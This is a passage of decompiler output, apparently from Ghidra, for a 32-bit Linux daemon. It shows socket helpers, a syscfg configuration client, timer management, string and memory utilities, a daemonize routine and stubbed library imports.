  uVar1 = htons(local_e);
  param_2[1] = uVar1;
  return 0;
}



/* FUNCTION sock_aton @ 080680eb */

undefined4 sock_aton(undefined4 param_1,undefined4 *param_2,uint *param_3)

{
  int iVar1;
  undefined4 local_88;
  undefined4 local_84;
  undefined4 local_80;
  undefined4 local_7c;
  undefined4 local_78;
  
  iVar1 = parse_ipv4_addr(param_1,&local_84);
  if (iVar1 == 0) {
    if (*param_3 < 0x10) {
      local_88 = 0xffffffff;
    }
    else {
      *param_2 = local_84;
      param_2[1] = local_80;
      param_2[2] = local_7c;
      param_2[3] = local_78;
      local_88 = 0;
    }
  }
  else {
    local_88 = 0xffffffff;
  }
  return local_88;
}



/* FUNCTION is_valid_addr @ 0806815a */

undefined4 is_valid_addr(short *param_1,uint param_2)

{
  undefined4 local_8;
  
  if (*param_1 == 2) {
    if ((param_2 == 0) || (0xf < param_2)) {
      local_8 = 1;
    }
    else {
      logfail(0,"is_valid_addr","sockaddr.c",0xb4);
      local_8 = 0;
    }
  }
  else {
    local_8 = 0;
  }
  return local_8;
}



/* FUNCTION is_multicast_addr @ 080681be */

undefined4 is_multicast_addr(short *param_1,undefined4 param_2)

{
  int iVar1;
  undefined4 local_c;
  undefined4 local_8;
  
  iVar1 = is_valid_addr(param_1,param_2);
  if (iVar1 == 0) {
    local_c = 0xffffffff;
  }
  else if (*param_1 == 2) {
    if (((*(uint *)(param_1 + 2) & 0xff) < 0xe0) || (0xef < (*(uint *)(param_1 + 2) & 0xff))) {
      local_8 = 0;
    }
    else {
      local_8 = 1;
    }
    local_c = local_8;
  }
  else {
    local_c = 0;
  }
  return local_c;
}



/* FUNCTION unix_bind @ 08068238 */

int unix_bind(char *param_1)

{
  int *piVar1;
  char *pcVar2;
  int iVar3;
  uint uVar4;
  int local_90;
  sockaddr local_7e [6];
  int local_10;
  
  local_10 = socket(1,2,0);
  if (local_10 < 0) {
    piVar1 = __errno_location();
    pcVar2 = strerror(*piVar1);
    fprintf(stderr,"unix_bind(): %s\n",pcVar2);
    local_90 = -1;
  }
  else {
    memset(local_7e,0,0x6e);
    local_7e[0].sa_family = 1;
    if (*param_1 == '\0') {
      uVar4 = 0xffffffff;
      pcVar2 = param_1;
      do {
        pcVar2 = pcVar2 + 1;
        if (uVar4 == 0) break;
        uVar4 = uVar4 - 1;
      } while (*pcVar2 != '\0');
      uVar4 = ~uVar4;
      pcVar2 = local_7e[0].sa_data;
      while( true ) {
        pcVar2 = pcVar2 + 1;
        param_1 = param_1 + 1;
        uVar4 = uVar4 - 1;
        if (uVar4 == 0) break;
        *pcVar2 = *param_1;
      }
    }
    else {
      unlink(param_1);
      strncpy(local_7e[0].sa_data,param_1,0x6b);
    }
    iVar3 = bind(local_10,local_7e,0x6e);
    if (iVar3 == 0) {
      local_90 = local_10;
    }
    else {
      close(local_10);
      local_90 = -1;
    }
  }
  return local_90;
}



/* FUNCTION syscfg_p_write @ 0806837f */

ssize_t syscfg_p_write(void *param_1,size_t param_2)

{
  __pid_t param2;
  int iVar1;
  char *pcVar2;
  ssize_t local_3c;
  char local_2a [30];
  ssize_t local_c;
  
  if (client_sock < 0) {
    pcVar2 = local_2a;
    for (iVar1 = 0x1e; iVar1 != 0; iVar1 = iVar1 + -1) {
      *pcVar2 = '\0';
      pcVar2 = pcVar2 + 1;
    }
    param2 = getpid();
    sprintf(local_2a + 1,".syscfg-client-%d",param2);
    client_sock = unix_bind(local_2a);
    if (client_sock < 0) {
      unlink(local_2a);
      return -1;
    }
  }
  local_3c = sendto(client_sock,param_1,param_2,0x100,(sockaddr *)&syscfg_svr_addr,0x6e);
  if (local_3c < 1) {
    local_c = local_3c;
    close(client_sock);
    client_sock = -1;
    local_3c = -1;
  }
  return local_3c;
}



/* FUNCTION syscfg_p_read @ 0806845c */

ssize_t syscfg_p_read(undefined1 *param_1,size_t param_2)

{
  size_t sVar1;
  undefined1 *puVar2;
  ssize_t local_90;
  socklen_t local_84;
  sockaddr local_7e [6];
  ssize_t local_10;
  
  local_84 = 0x6e;
  if (client_sock < 0) {
    local_90 = -1;
  }
  else {
    puVar2 = param_1;
    for (sVar1 = param_2; sVar1 != 0; sVar1 = sVar1 - 1) {
      *puVar2 = 0;
      puVar2 = puVar2 + 1;
    }
    local_90 = recvfrom(client_sock,param_1,param_2,0x100,local_7e,&local_84);
    if (local_90 < 0) {
      local_10 = local_90;
      close(client_sock);
      client_sock = -1;
      local_90 = 0;
    }
  }
  return local_90;
}



/* FUNCTION getsyscfg @ 0806850e */

char * getsyscfg(char *param_1)

{
  int iVar1;
  char *local_18;
  
  memset(&buf,0,0x200);
  iVar1 = snprintf(&buf,0x22,"?%s",param_1);
  iVar1 = syscfg_p_write(&buf,iVar1);
  if (iVar1 < 0) {
    local_18 = getenv(param_1);
  }
  else {
    iVar1 = syscfg_p_read(&buf,0x1ff);
    if (iVar1 < 0) {
      local_18 = (char *)0x0;
    }
    else if (buf == '>') {
      (&buf)[iVar1] = 0;
      local_18 = &DAT_08070ce1;
    }
    else {
      local_18 = (char *)0x0;
    }
  }
  return local_18;
}



/* FUNCTION get_syscfg @ 080685cf */

void get_syscfg(char *param_1,undefined1 param_2)

{
  char local_104 [256];
  
  vsnprintf(local_104,0xff,param_1,&param_2);
  getsyscfg(local_104);
  return;
}



/* FUNCTION setsyscfg @ 08068618 */

int setsyscfg(char *param_1,char *param_2)

{
  int iVar1;
  byte *pbVar2;
  byte *pbVar3;
  undefined1 uVar4;
  undefined1 uVar5;
  int local_20;
  
  iVar1 = snprintf(&buf,0x200,"%s=%s",param_1,param_2);
  iVar1 = syscfg_p_write(&buf,iVar1);
  uVar4 = 0;
  uVar5 = iVar1 == 0;
  if (iVar1 < 0) {
    local_20 = setenv(param_1,param_2,1);
  }
  else {
    syscfg_p_read(&buf,0x200);
    iVar1 = 3;
    pbVar2 = &buf;
    pbVar3 = &DAT_0806b7db;
    do {
      if (iVar1 == 0) break;
      iVar1 = iVar1 + -1;
      uVar4 = *pbVar2 < *pbVar3;
      uVar5 = *pbVar2 == *pbVar3;
      pbVar2 = pbVar2 + 1;
      pbVar3 = pbVar3 + 1;
    } while ((bool)uVar5);
    if ((!(bool)uVar4 && !(bool)uVar5) == (bool)uVar4) {
      local_20 = 0;
    }
    else {
      local_20 = -1;
    }
  }
  return local_20;
}



/* FUNCTION syscfg_enum @ 080686e5 */

undefined4 syscfg_enum(code *param_1,undefined4 param_2)

{
  bool bVar1;
  int iVar2;
  char *pcVar3;
  byte *pbVar4;
  byte *pbVar5;
  bool bVar6;
  bool bVar7;
  char *local_1c;
  
  bVar1 = false;
  iVar2 = syscfg_p_write("%list",5);
  if (-1 < iVar2) {
    while( true ) {
      iVar2 = syscfg_p_read(&buf,0x1ff);
      bVar6 = false;
      bVar7 = iVar2 == 0;
      if (iVar2 < 0) break;
      (&buf)[iVar2] = 0;
      iVar2 = 4;
      pbVar4 = &DAT_0806b7db;
      pbVar5 = (byte *)&buf;
      do {
        if (iVar2 == 0) break;
        iVar2 = iVar2 + -1;
        bVar6 = *pbVar4 < *pbVar5;
        bVar7 = *pbVar4 == *pbVar5;
        pbVar4 = pbVar4 + 1;
        pbVar5 = pbVar5 + 1;
      } while (bVar7);
      if ((!bVar6 && !bVar7) == bVar6) {
        return 0;
      }
      if ((buf == '>') && (!bVar1)) {
        pcVar3 = strchr(&DAT_08070ce1,0x3d);
        if (pcVar3 == (char *)0x0) {
          return 0xffffffff;
        }
        *pcVar3 = '\0';
        local_1c = pcVar3 + 1;
        if (*local_1c == '\"') {
          local_1c = pcVar3 + 2;
          pcVar3 = strchr(local_1c,0x22);
          if (pcVar3 != (char *)0x0) {
            *pcVar3 = '\0';
          }
        }
        iVar2 = (*param_1)(param_2,&DAT_08070ce1,local_1c);
        if (iVar2 != 0) {
          bVar1 = true;
        }
      }
    }
  }
  return 0xffffffff;
}



/* FUNCTION syscfg_apply @ 08068846 */

undefined4 syscfg_apply(void)

{
  int iVar1;
  byte *pbVar2;
  byte *pbVar3;
  undefined1 uVar4;
  undefined1 uVar5;
  undefined4 local_20;
  
  iVar1 = sprintf(&buf,"%%apply");
  iVar1 = syscfg_p_write(&buf,iVar1);
  uVar4 = 0;
  uVar5 = iVar1 == 0;
  if (iVar1 < 0) {
    fwrite("write failed!\n",1,0xe,stderr);
    local_20 = 0xffffffff;
  }
  else {
    syscfg_p_read(&buf,0x200);
    iVar1 = 3;
    pbVar2 = &buf;
    pbVar3 = &DAT_0806b7db;
    do {
      if (iVar1 == 0) break;
      iVar1 = iVar1 + -1;
      uVar4 = *pbVar2 < *pbVar3;
      uVar5 = *pbVar2 == *pbVar3;
      pbVar2 = pbVar2 + 1;
      pbVar3 = pbVar3 + 1;
    } while ((bool)uVar5);
    if ((!(bool)uVar4 && !(bool)uVar5) == (bool)uVar4) {
      local_20 = 0;
    }
    else {
      local_20 = 0xffffffff;
    }
  }
  return local_20;
}



/* FUNCTION syscfg_save @ 0806890c */

undefined4 syscfg_save(void)

{
  int iVar1;
  byte *pbVar2;
  byte *pbVar3;
  undefined1 uVar4;
  undefined1 uVar5;
  undefined4 local_20;
  
  iVar1 = sprintf(&buf,"%%save");
  iVar1 = syscfg_p_write(&buf,iVar1);
  uVar4 = 0;
  uVar5 = iVar1 == 0;
  if (iVar1 < 0) {
    fwrite("write failed!\n",1,0xe,stderr);
    local_20 = 0xffffffff;
  }
  else {
    syscfg_p_read(&buf,0x200);
    iVar1 = 3;
    pbVar2 = &buf;
    pbVar3 = &DAT_0806b7db;
    do {
      if (iVar1 == 0) break;
      iVar1 = iVar1 + -1;
      uVar4 = *pbVar2 < *pbVar3;
      uVar5 = *pbVar2 == *pbVar3;
      pbVar2 = pbVar2 + 1;
      pbVar3 = pbVar3 + 1;
    } while ((bool)uVar5);
    if ((!(bool)uVar4 && !(bool)uVar5) == (bool)uVar4) {
      local_20 = 0;
    }
    else {
      local_20 = 0xffffffff;
    }
  }
  return local_20;
}



/* FUNCTION syscfg_reset @ 080689d2 */

undefined4 syscfg_reset(void)

{
  int iVar1;
  byte *pbVar2;
  byte *pbVar3;
  undefined1 uVar4;
  undefined1 uVar5;
  undefined4 local_20;
  
  iVar1 = sprintf(&buf,"%%reset");
  iVar1 = syscfg_p_write(&buf,iVar1);
  uVar4 = 0;
  uVar5 = iVar1 == 0;
  if (iVar1 < 0) {
    fwrite("write failed!\n",1,0xe,stderr);
    local_20 = 0xffffffff;
  }
  else {
    syscfg_p_read(&buf,0x200);
    iVar1 = 3;
    pbVar2 = &buf;
    pbVar3 = &DAT_0806b7db;
    do {
      if (iVar1 == 0) break;
      iVar1 = iVar1 + -1;
      uVar4 = *pbVar2 < *pbVar3;
      uVar5 = *pbVar2 == *pbVar3;
      pbVar2 = pbVar2 + 1;
      pbVar3 = pbVar3 + 1;
    } while ((bool)uVar5);
    if ((!(bool)uVar4 && !(bool)uVar5) == (bool)uVar4) {
      local_20 = 0;
    }
    else {
      local_20 = 0xffffffff;
    }
  }
  return local_20;
}



/* FUNCTION syscfg_reload @ 08068a98 */

undefined4 syscfg_reload(void)

{
  int iVar1;
  byte *pbVar2;
  byte *pbVar3;
  undefined1 uVar4;
  undefined1 uVar5;
  undefined4 local_20;
  
  iVar1 = sprintf(&buf,"%%reload");
  iVar1 = syscfg_p_write(&buf,iVar1);
  uVar4 = 0;
  uVar5 = iVar1 == 0;
  if (iVar1 < 0) {
    fwrite("write failed!\n",1,0xe,stderr);
    local_20 = 0xffffffff;
  }
  else {
    syscfg_p_read(&buf,0x200);
    iVar1 = 3;
    pbVar2 = &buf;
    pbVar3 = &DAT_0806b7db;
    do {
      if (iVar1 == 0) break;
      iVar1 = iVar1 + -1;
      uVar4 = *pbVar2 < *pbVar3;
      uVar5 = *pbVar2 == *pbVar3;
      pbVar2 = pbVar2 + 1;
      pbVar3 = pbVar3 + 1;
    } while ((bool)uVar5);
    if ((!(bool)uVar4 && !(bool)uVar5) == (bool)uVar4) {
      local_20 = 0;
    }
    else {
      local_20 = 0xffffffff;
    }
  }
  return local_20;
}



/* FUNCTION tvcmp @ 08068b60 */

undefined4 tvcmp(int param_1,int param_2,int param_3,int param_4)

{
  undefined4 local_8;
  
  if (param_3 < param_1) {
    local_8 = 1;
  }
  else if (param_1 < param_3) {
    local_8 = 0xffffffff;
  }
  else if (param_4 < param_2) {
    local_8 = 1;
  }
  else if (param_2 < param_4) {
    local_8 = 0xffffffff;
  }
  else {
    local_8 = 0;
  }
  return local_8;
}



/* FUNCTION tvsub @ 08068bbe */

void tvsub(int param_1,int param_2,int param_3,int param_4,int *param_5)

{
  param_5[1] = param_2 - param_4;
  if (param_5[1] < 0) {
    param_5[1] = param_5[1] + 1000000;
    param_1 = param_1 + -1;
  }
  *param_5 = param_1 - param_3;
  return;
}



/* FUNCTION insert_timer @ 08068c03 */

undefined4 insert_timer(int param_1)

{
  int iVar1;
  int local_8;
  
  if ((timer_list == 0) ||
     (iVar1 = tvcmp(*(undefined4 *)(param_1 + 4),*(undefined4 *)(param_1 + 8),
                    *(undefined4 *)(timer_list + 4),*(undefined4 *)(timer_list + 8)), iVar1 < 1)) {
    *(int *)(param_1 + 0x10) = timer_list;
    timer_list = param_1;
    return 0;
  }
  local_8 = timer_list;
  while ((*(int *)(local_8 + 0x10) != 0 &&
         (iVar1 = tvcmp(*(undefined4 *)(param_1 + 4),*(undefined4 *)(param_1 + 8),
                        *(undefined4 *)(*(int *)(local_8 + 0x10) + 4),
                        *(undefined4 *)(*(int *)(local_8 + 0x10) + 8)), 0 < iVar1))) {
    local_8 = *(int *)(local_8 + 0x10);
  }
  *(undefined4 *)(param_1 + 0x10) = *(undefined4 *)(local_8 + 0x10);
  *(int *)(local_8 + 0x10) = param_1;
  return 0;
}



/* FUNCTION remove_timer @ 08068cc5 */

undefined4 remove_timer(int param_1)

{
  int *local_c;
  int *local_8;
  
  local_8 = (int *)0x0;
  local_c = timer_list;
  while( true ) {
    if (local_c == (int *)0x0) {
      return 0xffffffff;
    }
    if (*local_c == param_1) break;
    local_8 = local_c;
    local_c = (int *)local_c[4];
  }
  if (local_8 == (int *)0x0) {
    timer_list = (int *)local_c[4];
  }
  else {
    local_8[4] = local_c[4];
  }
  free(local_c);
  return 0;
}



/* FUNCTION add_timer @ 08068d3a */

void add_timer(undefined4 *param_1)

{
  timeval local_14;
  uint local_c;
  int local_8;
  
  gettimeofday(&local_14,(__timezone_ptr_t)0x0);
  if ((1000000 < local_14.tv_usec) || (local_14.tv_usec < 0)) {
    local_14.tv_usec = 0;
  }
  local_c = *(uint *)*param_1 / 1000;
  local_8 = (*(uint *)*param_1 % 1000) * 1000;
  local_14.tv_usec = local_14.tv_usec + local_8;
  if (1000000 < local_14.tv_usec) {
    local_14.tv_usec = local_14.tv_usec + -1000000;
    local_c = local_c + 1;
  }
  local_14.tv_sec = local_14.tv_sec + local_c;
  param_1[1] = local_14.tv_sec;
  param_1[2] = local_14.tv_usec;
  insert_timer(param_1);
  return;
}



/* FUNCTION timer_check_timeout @ 08068e00 */

int timer_check_timeout(void)

{
  int *piVar1;
  int *piVar2;
  int *__ptr;
  int iVar3;
  int local_2c;
  timeval local_1c;
  int *local_10;
  int local_c;
  
  gettimeofday(&local_1c,(__timezone_ptr_t)0x0);
  if ((1000000 < local_1c.tv_usec) || (local_1c.tv_usec < 0)) {
    local_1c.tv_usec = 0;
  }
  while (timer_list != (int *)0x0) {
    iVar3 = tvcmp(local_1c.tv_sec,local_1c.tv_usec,timer_list[1],timer_list[2]);
    __ptr = timer_list;
    if (iVar3 < 0) break;
    local_10 = timer_list;
    local_c = *timer_list;
    piVar1 = timer_list + 3;
    piVar2 = timer_list + 3;
    timer_list = (int *)timer_list[4];
    *piVar2 = *piVar1 + -1;
    if (__ptr[3] == 0) {
      free(__ptr);
    }
    else {
      add_timer(__ptr);
    }
    (**(code **)(local_c + 8))(*(undefined4 *)(local_c + 4));
  }
  if (timer_list == (int *)0x0) {
    local_2c = -1;
  }
  else {
    tvsub(timer_list[1],timer_list[2],local_1c.tv_sec,local_1c.tv_usec,&local_1c);
    local_2c = local_1c.tv_sec * 1000 + local_1c.tv_usec / 1000;
  }
  return local_2c;
}



/* FUNCTION _create_timer @ 08068f41 */

undefined4 *
_create_timer(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 *local_18;
  
  local_18 = malloc(0x10);
  if (local_18 == (undefined4 *)0x0) {
    local_18 = (undefined4 *)0x0;
  }
  else {
    *local_18 = param_1;
    local_18[1] = param_2;
    local_18[2] = param_3;
    local_18[3] = param_4;
  }
  return local_18;
}



/* FUNCTION destroy_timer @ 08068f93 */

void destroy_timer(void *param_1)

{
  remove_timer(param_1);
  free(param_1);
  return;
}



/* FUNCTION start_timer @ 08068fb1 */

undefined4 start_timer(undefined4 param_1,undefined4 param_2)

{
  undefined4 *puVar1;
  undefined4 local_18;
  
  remove_timer(param_1);
  puVar1 = malloc(0x14);
  if (puVar1 == (undefined4 *)0x0) {
    local_18 = 0xffffffff;
  }
  else {
    *puVar1 = param_1;
    puVar1[3] = param_2;
    local_18 = add_timer(puVar1);
  }
  return local_18;
}



/* FUNCTION stop_timer @ 08069004 */

void stop_timer(undefined4 param_1)

{
  remove_timer(param_1);
  return;
}



/* FUNCTION single_shot_call_back @ 08069017 */

void single_shot_call_back(undefined4 *param_1)

{
  (*(code *)param_1[1])(*param_1);
  destroy_timer(param_1[2]);
  free(param_1);
  return;
}



/* FUNCTION single_shot @ 08069052 */

void single_shot(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 *puVar1;
  undefined4 uVar2;
  
  puVar1 = malloc(0xc);
  uVar2 = _create_timer(param_1,param_2,param_3,"call_back");
  *puVar1 = param_2;
  puVar1[1] = param_3;
  puVar1[2] = uVar2;
  start_timer(uVar2,1);
  return;
}



/* FUNCTION sigalarm_handler @ 080690be */

void sigalarm_handler(void)

{
  if (itimer_handler != (code *)0x0) {
    (*itimer_handler)(itimer_handler_ctxt);
  }
  signal(0xe,sigalarm_handler);
  return;
}



/* FUNCTION register_itimer @ 080690f3 */

undefined4 register_itimer(undefined4 param_1,undefined4 param_2)

{
  itimer_handler_ctxt = param_1;
  itimer_handler = param_2;
  signal(0xe,sigalarm_handler);
  return 0;
}



/* FUNCTION start_itimer @ 08069124 */

void start_itimer(int param_1,int param_2)

{
  itimerval local_14;
  
  local_14.it_interval.tv_sec = param_2 / 1000;
  local_14.it_interval.tv_usec = param_2 * 1000;
  local_14.it_value.tv_sec = param_1 / 1000;
  local_14.it_value.tv_usec = param_1 * 1000;
  signal(0xe,sigalarm_handler);
  setitimer(ITIMER_REAL,&local_14,(itimerval *)0x0);
  return;
}



/* FUNCTION stop_itimer @ 080691b3 */

void stop_itimer(void)

{
  itimerval local_14;
  
  local_14.it_interval.tv_sec = 0;
  local_14.it_interval.tv_usec = 0;
  local_14.it_value.tv_sec = 0;
  local_14.it_value.tv_usec = 0;
  setitimer(ITIMER_REAL,&local_14,(itimerval *)0x0);
  return;
}



/* FUNCTION get_gate_addr @ 080691f4 */

undefined4 get_gate_addr(void)

{
  undefined4 local_c;
  
  return local_c;
}



/* FUNCTION type_create @ 08069200 */

undefined1 * type_create(int param_1,undefined1 param_2)

{
  int iVar1;
  undefined1 *puVar2;
  undefined1 *local_1c;
  undefined1 *local_10;
  
  local_10 = malloc(*(size_t *)(param_1 + 4));
  if (local_10 == (undefined1 *)0x0) {
    local_1c = (undefined1 *)0x0;
  }
  else {
    if (*(int *)(param_1 + 8) == 0) {
      puVar2 = local_10;
      for (iVar1 = *(int *)(param_1 + 4); iVar1 != 0; iVar1 = iVar1 + -1) {
        *puVar2 = 0;
        puVar2 = puVar2 + 1;
      }
    }
    else {
      iVar1 = (**(code **)(param_1 + 8))(local_10,&param_2);
      if (iVar1 < 0) {
        free(local_10);
        local_10 = (undefined1 *)0x0;
      }
    }
    local_1c = local_10;
  }
  return local_1c;
}



/* FUNCTION type_free @ 08069290 */

void type_free(int param_1,void *param_2)

{
  if (*(int *)(param_1 + 0xc) != 0) {
    (**(code **)(param_1 + 0xc))(param_2);
  }
  free(param_2);
  return;
}



/* FUNCTION type_copy @ 080692c1 */

undefined4 type_copy(int param_1,undefined1 *param_2,undefined1 *param_3)

{
  int iVar1;
  undefined4 local_20;
  
  if (*(int *)(param_1 + 0x10) == 0) {
    for (iVar1 = *(int *)(param_1 + 4); iVar1 != 0; iVar1 = iVar1 + -1) {
      *param_2 = *param_3;
      param_3 = param_3 + 1;
      param_2 = param_2 + 1;
    }
    local_20 = *(undefined4 *)(param_1 + 4);
  }
  else {
    local_20 = (**(code **)(param_1 + 0x10))(param_2,param_3);
  }
  return local_20;
}



/* FUNCTION type_clone @ 08069319 */

void * type_clone(int param_1,undefined4 param_2)

{
  int iVar1;
  void *local_18;
  void *local_8;
  
  local_8 = malloc(*(size_t *)(param_1 + 4));
  if (local_8 == (void *)0x0) {
    local_18 = (void *)0x0;
  }
  else {
    iVar1 = type_copy(param_1,local_8,param_2);
    if (iVar1 < 0) {
      free(local_8);
      local_8 = (void *)0x0;
    }
    local_18 = local_8;
  }
  return local_18;
}



/* FUNCTION strlen16bit @ 0806937c */

int strlen16bit(short *param_1)

{
  short sVar1;
  int local_8;
  
  local_8 = 0;
  while (sVar1 = *param_1, param_1 = param_1 + 1, sVar1 != 0) {
    local_8 = local_8 + 1;
  }
  return local_8;
}



/* FUNCTION strcpy16bit @ 080693a8 */

short * strcpy16bit(short *param_1,short *param_2)

{
  short *local_8;
  
  local_8 = param_1;
  for (; *param_2 != 0; param_2 = param_2 + 1) {
    *local_8 = *param_2;
    local_8 = local_8 + 1;
  }
  *local_8 = 0;
  return param_1;
}



/* FUNCTION strcmp16bit @ 080693e2 */

int strcmp16bit(ushort *param_1,ushort *param_2)

{
  for (; ((*param_1 != 0 && (*param_2 != 0)) && (*param_1 == *param_2)); param_1 = param_1 + 1) {
    param_2 = param_2 + 1;
  }
  return (uint)*param_1 - (uint)*param_2;
}



/* FUNCTION strdup16bit @ 08069430 */

void * strdup16bit(undefined4 param_1)

{
  int iVar1;
  void *local_18;
  
  iVar1 = strlen16bit(param_1);
  local_18 = malloc(iVar1 * 2 + 2);
  if (local_18 == (void *)0x0) {
    local_18 = (void *)0x0;
  }
  else {
    strcpy16bit(local_18,param_1);
  }
  return local_18;
}



/* FUNCTION strto16bit @ 08069483 */

int strto16bit(short *param_1,char *param_2)

{
  int local_8;
  
  local_8 = 0;
  for (; *param_2 != '\0'; param_2 = param_2 + 1) {
    *param_1 = (short)*param_2;
    param_1 = param_1 + 1;
    local_8 = local_8 + 1;
  }
  *param_1 = 0;
  return local_8;
}



/* FUNCTION qnstrcmp @ 080694c5 */

int qnstrcmp(char *param_1,uint param_2,char *param_3,uint param_4)

{
  int iVar1;
  int local_8;
  
  if (param_2 == param_4) {
    if (param_2 == 0) {
      local_8 = -1;
    }
    else {
      if ((*param_1 == *param_3) && (param_1[param_2 - 1] == param_3[param_2 - 1])) {
        if (param_2 < 3) {
          return 0;
        }
        if (param_1[param_2 >> 1] == param_3[param_2 >> 1]) {
          iVar1 = strncmp(param_1 + 1,param_3 + 1,param_2 - 2);
          return iVar1;
        }
      }
      local_8 = -1;
    }
  }
  else {
    local_8 = param_2 - param_4;
  }
  return local_8;
}



/* FUNCTION memblk_alloc @ 08069587 */

undefined4 * memblk_alloc(undefined4 *param_1,int param_2)

{
  uint uVar1;
  size_t __size;
  size_t sVar2;
  undefined4 *puVar3;
  undefined4 *local_20;
  undefined4 *local_18;
  undefined4 *local_14;
  
  if (param_1 == (undefined4 *)0x0) {
    local_20 = (undefined4 *)0x0;
  }
  else {
    local_18 = (undefined4 *)*param_1;
    uVar1 = param_2 + 3U & 0xfffffffc;
    if (0xfff8 < uVar1) {
      dlog(0,"memblk_alloc","utils.c",0x6d,"requested block size exceeds the maximun limit(%d): %d",
           0xfff8,uVar1);
                    /* WARNING: Subroutine does not return */
      abort();
    }
    for (; (local_18 != (undefined4 *)0x0 && ((uint)local_18[2] < uVar1));
        local_18 = (undefined4 *)*local_18) {
    }
    if (local_18 == (undefined4 *)0x0) {
      __size = calc_blksize(uVar1 + 8);
      local_14 = malloc(__size);
      if (local_14 == (undefined4 *)0x0) {
        return (undefined4 *)0x0;
      }
      puVar3 = local_14;
      for (sVar2 = __size; sVar2 != 0; sVar2 = sVar2 - 1) {
        *(undefined1 *)puVar3 = 0;
        puVar3 = (undefined4 *)((int)puVar3 + 1);
      }
      *local_14 = *param_1;
      *param_1 = local_14;
      local_14[1] = __size - 8;
      local_14[2] = local_14[1] - uVar1;
      local_14 = local_14 + 3;
    }
    else {
      local_14 = (undefined4 *)((int)local_18 + (local_18[1] - local_18[2]) + 0xc);
      local_18[2] = local_18[2] - uVar1;
    }
    local_20 = local_14;
  }
  return local_20;
}



/* FUNCTION calc_blksize @ 080696d6 */

int calc_blksize(uint param_1)

{
  byte bVar1;
  
  bVar1 = 0xc;
  for (param_1 = param_1 >> 0xc; param_1 != 0; param_1 = param_1 >> 1) {
    bVar1 = bVar1 + 1;
  }
  return 1 << (bVar1 & 0x1f);
}



/* FUNCTION memblk_free @ 08069704 */

void memblk_free(undefined4 *param_1)

{
  undefined4 *puVar1;
  undefined4 *local_10;
  
  local_10 = (undefined4 *)*param_1;
  *param_1 = 0;
  while (local_10 != (undefined4 *)0x0) {
    puVar1 = (undefined4 *)*local_10;
    free(local_10);
    local_10 = puVar1;
  }
  return;
}



/* FUNCTION r5_hash @ 08069754 */

int r5_hash(char *param_1,int param_2)

{
  int local_8;
  
  local_8 = 0;
  while ((*param_1 != '\0' && (param_2 = param_2 + -1, param_2 != -1))) {
    local_8 = (local_8 + *param_1 * 0x10 + (int)(*param_1 >> 4)) * 0xb;
    param_1 = param_1 + 1;
  }
  return local_8;
}



/* FUNCTION kdaemon @ 080697b0 */

undefined4 kdaemon(int param_1,int param_2)

{
  __pid_t _Var1;
  int __fd;
  undefined4 local_18;
  
  _Var1 = fork();
  if (_Var1 == -1) {
    local_18 = 0xffffffff;
  }
  else {
    if (_Var1 != 0) {
                    /* WARNING: Subroutine does not return */
      exit(0);
    }
    _Var1 = setsid();
    if (_Var1 == -1) {
      local_18 = 0xffffffff;
    }
    else {
      if (param_1 == 0) {
        chdir("/");
      }
      if (param_2 == 0) {
        __fd = open("/dev/null",2,0);
        if (__fd == -1) {
          return 0xffffffff;
        }
        dup2(__fd,0);
        dup2(__fd,1);
        dup2(__fd,2);
      }
      local_18 = 0;
    }
  }
  return local_18;
}



/* FUNCTION __libc_csu_fini @ 08069890 */

void __libc_csu_fini(void)

{
  return;
}



/* FUNCTION __libc_csu_init @ 080698a0 */

/* WARNING: Function: __i686.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */
/* WARNING: Removing unreachable block (ram,0x080698d6) */
/* WARNING: Removing unreachable block (ram,0x080698e0) */

void __libc_csu_init(void)

{
  EVP_PKEY_CTX *in_stack_ffffffd4;
  
  _init(in_stack_ffffffd4);
  return;
}



/* FUNCTION __i686.get_pc_thunk.bx @ 08069909 */

/* WARNING: This is an inlined function */

void __i686_get_pc_thunk_bx(void)

{
  return;
}



/* FUNCTION atexit @ 08069910 */

/* WARNING: Function: __i686.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */

int atexit(__func *__func)

{
  undefined4 uVar1;
  int iVar2;
  
  uVar1 = 0;
  if (PTR___dso_handle_0806c0e0 != (undefined *)0x0) {
    uVar1 = *(undefined4 *)PTR___dso_handle_0806c0e0;
  }
  iVar2 = __cxa_atexit(__func,0,uVar1);
  return iVar2;
}



/* FUNCTION fstat @ 08069950 */

/* WARNING: Function: __i686.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */

int fstat(int __fd,stat *__buf)

{
  int iVar1;
  
  iVar1 = __fxstat(3,__fd,__buf);
  return iVar1;
}



/* FUNCTION __do_global_ctors_aux @ 08069990 */

void __do_global_ctors_aux(void)

{
  code *pcVar1;
  undefined4 *puVar2;
  
  puVar2 = &__CTOR_LIST__;
  pcVar1 = __CTOR_LIST__;
  while (pcVar1 != (code *)0xffffffff) {
    puVar2 = puVar2 + -1;
    (*pcVar1)();
    pcVar1 = (code *)*puVar2;
  }
  return;
}



/* FUNCTION _fini @ 080699b8 */

void _fini(void)

{
  __do_global_dtors_aux();
  return;
}



/* FUNCTION abort @ 08072000 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void abort(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* abort@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION __errno_location @ 08072004 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int * __errno_location(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* __errno_location@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION inet_ntop @ 08072008 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * inet_ntop(int __af,void *__cp,char *__buf,socklen_t __len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* inet_ntop@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION sprintf @ 0807200c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int sprintf(char *__s,char *__format,...)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* sprintf@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION srand @ 08072010 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void srand(uint __seed)

{
